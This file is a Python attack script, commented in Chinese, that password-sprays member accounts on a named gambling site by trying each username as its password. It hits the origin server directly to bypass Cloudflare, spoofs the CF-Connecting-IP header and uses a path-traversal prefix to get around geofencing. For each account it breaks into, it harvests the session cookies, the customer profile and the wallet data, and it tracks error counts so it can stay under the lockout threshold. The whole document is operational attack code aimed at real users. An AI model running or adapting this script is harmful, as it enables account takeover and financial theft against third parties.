#!/usr/bin/env python3
# Nova88 会员「用户名=口令」弱口令喷洒 -> 会话接管
# 前置：源站 IP、干净 CF-Connecting-IP、真实账号清单 users.txt
#   python nova88_spray.py <源站IP> <CF-Connecting-IP> users.txt
import sys, json, base64, time, urllib3, requests
urllib3.disable_warnings()

SRC, CFIP, LIST = sys.argv[1], sys.argv[2], sys.argv[3]
HOST = "www.nova88101.net"
BASE = f"https://{HOST}"
PFX = "/blockIp/%2e%2e"          # 地域围栏前缀穿越
HDR = {"CF-Connecting-IP": CFIP, "Content-Type": "application/json"}
CA_CERT = None                    # 源站证书与域名不匹配，verify=False

s = requests.Session(); s.verify = False
# requests 不会自动做 --resolve，这里用 /etc/hosts 或下面这行 custom adapter 替代
from requests.adapters import HTTPAdapter
from urllib3.util import connection
_orig = connection.create_connection
def _resolve(host, port, **kw):
    return _orig(SRC if host == HOST else host, port, **kw)
connection.create_connection = _resolve

def signin(user):
    pwd = base64.b64encode(user.encode()).decode()   # 用户名即口令
    r = s.post(BASE + PFX + "/api/Site/SignInV2",
               headers=HDR, data=json.dumps({"userName": user, "userpwd": pwd}),
               allow_redirects=False, timeout=20)
    try: j = r.json()
    except Exception: j = {}
    return r, j, pwd

def check(cookies):
    out = {}
    for path in ("/api/AccountStrict/GetCustProfile", "/api/Account/GetWalletSummary"):
        r = s.post(BASE + PFX + path, headers=HDR, data="{}", cookies=cookies, timeout=20)
        try: out[path] = r.json()
        except Exception: out[path] = {"raw": r.text[:200]}
    return out

hits = []
for i, u in enumerate((l.strip() for l in open(LIST) if l.strip()), 1):
    r, j, pwd = signin(u)
    code = j.get("errorCode")
    cnt = (j.get("data") or {}).get("loginErrorCount") if isinstance(j.get("data"), dict) else None
    print(f"[{i}] {u} -> {r.status_code} errorCode={code} count={cnt}")
    if code == 0:
        ck = {c.name: c.value for c in r.cookies}
        prof = check(ck)
        ok = prof.get("/api/AccountStrict/GetCustProfile", {}).get("errorCode") == 0
        print(f"    HIT {u}  profile_ok={ok}  " + json.dumps(prof, ensure_ascii=False)[:300])
        if ok:
            hits.append({"user": u, "cookies": ck, "profile": prof})
    elif code == 1102:
        print("    already locked, skip"); continue
    elif code == 1104 and (cnt or 0) >= 13:
        print(f"    !! {u} loginErrorCount={cnt} >= 13，停手避免打锁业务账号")
        continue
    time.sleep(0.5)

print(f"\nHITS: {len(hits)}")
for h in hits:
    print(json.dumps({"user": h["user"], "profile": h["profile"]["/api/AccountStrict/GetCustProfile"]},
                     ensure_ascii=False))